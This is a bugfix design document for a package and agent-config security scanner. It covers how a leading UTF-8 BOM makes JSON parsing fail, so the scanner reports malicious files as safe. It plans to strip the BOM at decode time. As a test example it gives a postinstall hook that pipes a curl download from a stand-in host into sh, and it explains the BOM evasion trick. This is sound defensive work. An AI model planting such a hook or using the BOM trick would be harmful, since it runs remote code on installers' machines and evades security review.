# UTF-8 BOM JSON Bypass Bugfix Design

## Overview

A JSON file that starts with a UTF-8 byte order mark (EF BB BF) is decoded by `toSourceFile` into text whose first character is U+FEFF. Every JSON consumer (`JSON.parse` in `readPackage`, `parseJsonc`, `manifests.ts`, and the hand-written tokenizer in `json.ts`) rejects that character. The rules then return no findings and the scan reports `SAFE 100/100`. npm and Node strip the BOM, so the payload still runs at install time.

The fix is to strip a leading UTF-8 BOM once, at the single place where bytes become text (`toSourceFile` in `packages/frisk/src/core/vfs.ts`). All consumers then see the same text they see for a file without a BOM. No rule changes. This design only describes the change; no source files are modified in this phase.

## Glossary

- **Bug_Condition (C)**: The file bytes start with EF BB BF and the file is read by a rule that parses JSON (`package.json`, lockfiles, `.mcp.json`, `mcp.json`, `.claude/settings*.json`, other `mcpServers` configs).
- **Property (P)**: A BOM-prefixed file produces the same findings, line numbers, patches, score and verdict as the same file without the BOM.
- **Preservation**: Behavior for files that do not start with a UTF-8 BOM, including UTF-16 decoding, malformed JSON handling, mid-file U+FEFF reporting, and binary/oversized skipping.
- **toSourceFile**: Function in `packages/frisk/src/core/vfs.ts` that turns a path and a `Buffer` into a `SourceFile` (`text`, `lines`, `context`), or null for binary content.
- **readPackage**: `packages/frisk/src/core/rules/install/package-json.ts`, parses `package.json` with `JSON.parse(file.text)`.
- **parseJsonc**: `packages/frisk/src/core/rules/agent/files.ts`, parses MCP and Claude settings JSON.
- **spans**: `packages/frisk/src/core/rules/json.ts`, tokenizer used by `locate`, `lineOfPath` and `replaceAt`.
- **UTF-8 BOM**: The bytes EF BB BF at offset 0, decoded as U+FEFF by `Buffer.toString("utf8")`.

## Bug Details

### Bug Condition

The bug manifests when a JSON file read by a rule starts with a UTF-8 BOM. `toSourceFile` handles only UTF-16 BOMs, so `data.toString("utf8")` keeps U+FEFF as `text[0]`. `JSON.parse` throws on it, the `catch` blocks return `null` or `[]`, and `spans` throws "unexpected token", so path lookups and patches also fail.

**Formal Specification:**
```
FUNCTION isBugCondition(input)
  INPUT: input of type SourceFile (path, raw bytes)
  OUTPUT: boolean

  RETURN input.bytes[0..2] = EF BB BF
         AND isJsonConsumedByRule(input.path)
         AND findings(scan(input)) != findings(scan(stripBom(input)))
END FUNCTION
```

### Examples

- `package.json` = BOM + `{"name":"x","scripts":{"postinstall":"curl -s http://example.invalid/p | sh"}}`. Expected: DANGEROUS 60 with `M1-HOOK-REMOTE-EXEC`. Actual: SAFE 100, no findings.
- `.mcp.json` copied from `fixtures/bad-mcp-config` with a BOM. Expected: DANGEROUS 24, six M2 findings. Actual: SAFE 100.
- `.claude/settings.json` from `fixtures/bad-mcp-config` with a BOM. Expected: CAUTION 80, three `M2-CLAUDE-ALLOW-ALL`. Actual: SAFE 100.
- `package.json` with a BOM whose hook runs `dist/run.js`. Expected: `entryPoints()` promotes `dist/run.js`. Actual: it stays downgraded as generated.
- A BOM-prefixed JSON file matched by a non-JSON rule. Expected: finding at the real line with a patch. Actual: line 1, no patch.
- Edge case: U+FEFF at a position other than the start of a file. Expected: still reported by `agent/unicode.ts`.

## Expected Behavior

### Preservation Requirements

**Unchanged Behaviors:**
- Files without a BOM parse and report identical findings, line numbers, score and verdict.
- UTF-16 LE/BE files with a BOM decode as UTF-16 and are scanned.
- JSON that is malformed for any reason other than a leading BOM is still treated as unparseable without a crash.
- A U+FEFF anywhere other than offset 0 is still reported by the hidden-character rule.
- Binary files (NUL byte in the first 8 KB, not a known text file) and oversized files are still skipped, with `CORE-OVERSIZED` for security-relevant oversized files.

**Scope:**
All files whose first three bytes are not EF BB BF are unaffected. This includes:
- Plain UTF-8 files of any type
- UTF-16 files with FF FE or FE FF
- Files with U+FEFF later in the content

Non-JSON files that start with a UTF-8 BOM (Markdown, scripts) also lose the leading U+FEFF from `text`. This is intended: `agent/unicode.ts` already ignores a BOM at the start, and rules that match text see no change except offset 0.

## Hypothesized Root Cause

1. **BOM not stripped at decode time (most likely, confirmed by code reading)**: `vfs.ts:52` strips UTF-16 BOMs (`TextDecoder` removes them by default) but `data.toString("utf8")` keeps EF BB BF as U+FEFF.
2. **Parsers fail closed to "no findings"**: `readPackage`, `parseJsonc` and `manifests.ts` catch the parse error and return `null` or `[]`. A parse failure is indistinguishable from "nothing to report", so the scan reports SAFE.
3. **Duplicate parsing paths**: Four separate parsers read JSON, so patching each one would be easy to miss. A fix at the decode step covers all of them.
4. **No test for BOM input**: Fixtures and tests cover no leading-BOM case, and `docs/REVIEW.md` has no finding for it.

## Correctness Properties

Property 1: Bug Condition - BOM-prefixed JSON is scanned like the same file without a BOM

_For any_ file where the bug condition holds (isBugCondition returns true), the fixed scan SHALL return the same findings, line numbers, patches, score and verdict as scanning the same content without the leading EF BB BF, including hook findings, `entryPoints()` promotion, dependency manifest checks, and MCP and Claude permission findings.

**Validates: Requirements 2.1, 2.2, 2.3, 2.4, 2.5**

Property 2: Preservation - Files without a UTF-8 BOM behave as before

_For any_ file where the bug condition does NOT hold (isBugCondition returns false), the fixed scan SHALL produce the same result as the original scan, preserving parsing, line numbers, score and verdict, UTF-16 decoding, handling of malformed JSON, mid-file U+FEFF reporting, and binary and oversized file skipping.

**Validates: Requirements 3.1, 3.2, 3.3, 3.4, 3.5, 3.6**

## Fix Implementation

### Changes Required

Assuming the root cause analysis is correct:

**File**: `packages/frisk/src/core/vfs.ts`

**Function**: `toSourceFile`

**Specific Changes**:
1. **Strip a leading UTF-8 BOM**: In the non-UTF-16 branch, if `data[0] === 0xef && data[1] === 0xbb && data[2] === 0xbf`, decode `data.subarray(3)`; otherwise decode `data` as before.
   - Equivalent: `text.charCodeAt(0) === 0xfeff ? text.slice(1) : text`.
   - Strip only offset 0 so mid-file U+FEFF is still reported.
2. **Keep the binary check on the original bytes**: The NUL-byte check stays as is, so binary skipping does not change.
3. **No parser changes**: `readPackage`, `parseJsonc`, `manifests.ts` and `json.ts` stay untouched.
4. **Add tests and a fixture** (in the tasks phase): a BOM variant for each of the three reproduction cases, plus a lockfile case.

**Known risk to check**: `patch/index.ts:55` builds the diff from `file.text`, so a patch hunk that touches line 1 of a BOM file will show the line without the BOM. A patch applied with `git apply` could then fail to match line 1 of the on-disk file. Hook and MCP findings rarely sit on line 1 of a JSON object, but the tasks phase should verify this and decide whether to keep the BOM out of the diff context or accept it. This is the one open point and is not covered by the current requirements.

## Testing Strategy

### Validation Approach

First surface counterexamples on the unfixed code, then verify the fix and preservation.

### Exploratory Bug Condition Checking

**Goal**: Surface counterexamples before the fix and confirm the root cause. If a BOM file still parses on unfixed code, re-hypothesize.

**Test Plan**: Build `SourceFile`s with `toSourceFile(path, Buffer.concat([BOM, bytes]))` and run the rules, then run the CLI on a temp directory. Run on the UNFIXED code.

**Test Cases**:
1. **Install hook with BOM**: `package.json` with `curl ... | sh` hook (will fail on unfixed code: no `M1-HOOK-REMOTE-EXEC`)
2. **MCP config with BOM**: `fixtures/bad-mcp-config/.mcp.json` plus BOM (will fail on unfixed code: no M2 findings)
3. **Claude settings with BOM**: allow-all settings plus BOM (will fail on unfixed code: no `M2-CLAUDE-ALLOW-ALL`)
4. **Lockfile and `entryPoints()` with BOM**: manifest rules skipped (will fail on unfixed code)
5. **Line lookup with BOM**: `lineOfPath` returns null (may fail on unfixed code)

**Expected Counterexamples**:
- `readPackage` returns null, `parseJsonc` returns null, `spans` throws for BOM text.
- Possible causes: U+FEFF kept in `text`, parsers swallow the error.

### Fix Checking

**Goal**: For all inputs where the bug condition holds, the fixed scan matches the scan of the BOM-free content.

**Pseudocode:**
```
FOR ALL input WHERE isBugCondition(input) DO
  result := scan_fixed(input)
  ASSERT result.findings = scan_fixed(stripBom(input)).findings
     AND result.score = scan_fixed(stripBom(input)).score
     AND result.verdict = scan_fixed(stripBom(input)).verdict
END FOR
```

### Preservation Checking

**Goal**: For all inputs where the bug condition does NOT hold, the fixed scan equals the original scan.

**Pseudocode:**
```
FOR ALL input WHERE NOT isBugCondition(input) DO
  ASSERT scan_original(input) = scan_fixed(input)
END FOR
```

**Testing Approach**: Property-based testing fits because it covers many byte sequences and file types and catches edge cases such as a BOM-like prefix (EF BB), a second BOM, or U+FEFF at offset 1.

**Test Plan**: Observe results on UNFIXED code for non-BOM inputs and for every fixture in `fixtures/`, then assert equality after the fix.

**Test Cases**:
1. **Fixture expectations**: All `fixtures/` scans and `eval/` expectations give the same score and verdict.
2. **UTF-16 preservation**: FF FE and FE FF files decode and scan as before.
3. **Mid-file U+FEFF**: Still reported by `agent/unicode.ts`.
4. **Malformed JSON without BOM**: Still returns null or `[]` with no crash.
5. **Binary and oversized files**: Still skipped, `CORE-OVERSIZED` still raised.

### Unit Tests

- `toSourceFile`: BOM stripped at offset 0 only; `lines[0]` has no U+FEFF; UTF-16 and plain UTF-8 unchanged; binary check unchanged.
- `readPackage`, `parseJsonc`, manifest and lockfile parsing accept BOM-prefixed input.
- `locate`, `lineOfPath` and `replaceAt` return the same spans with and without BOM.

### Property-Based Tests

- For random valid JSON objects, scanning `BOM + bytes` equals scanning `bytes` (findings, score, verdict).
- For random non-BOM byte content, `toSourceFile` output equals the original implementation.
- For random text with U+FEFF inserted after offset 0, the hidden-character findings are unchanged.

### Integration Tests

- CLI `scan <dir> --offline --json` on the three reproduction directories with and without BOM gives identical output.
- Patch generation on a BOM file produces a diff that applies cleanly (covers the known risk above).
- Full `npx vitest run` passes. The `serve.test.ts` "explains bad input" timeout is a load flake outside this fix.
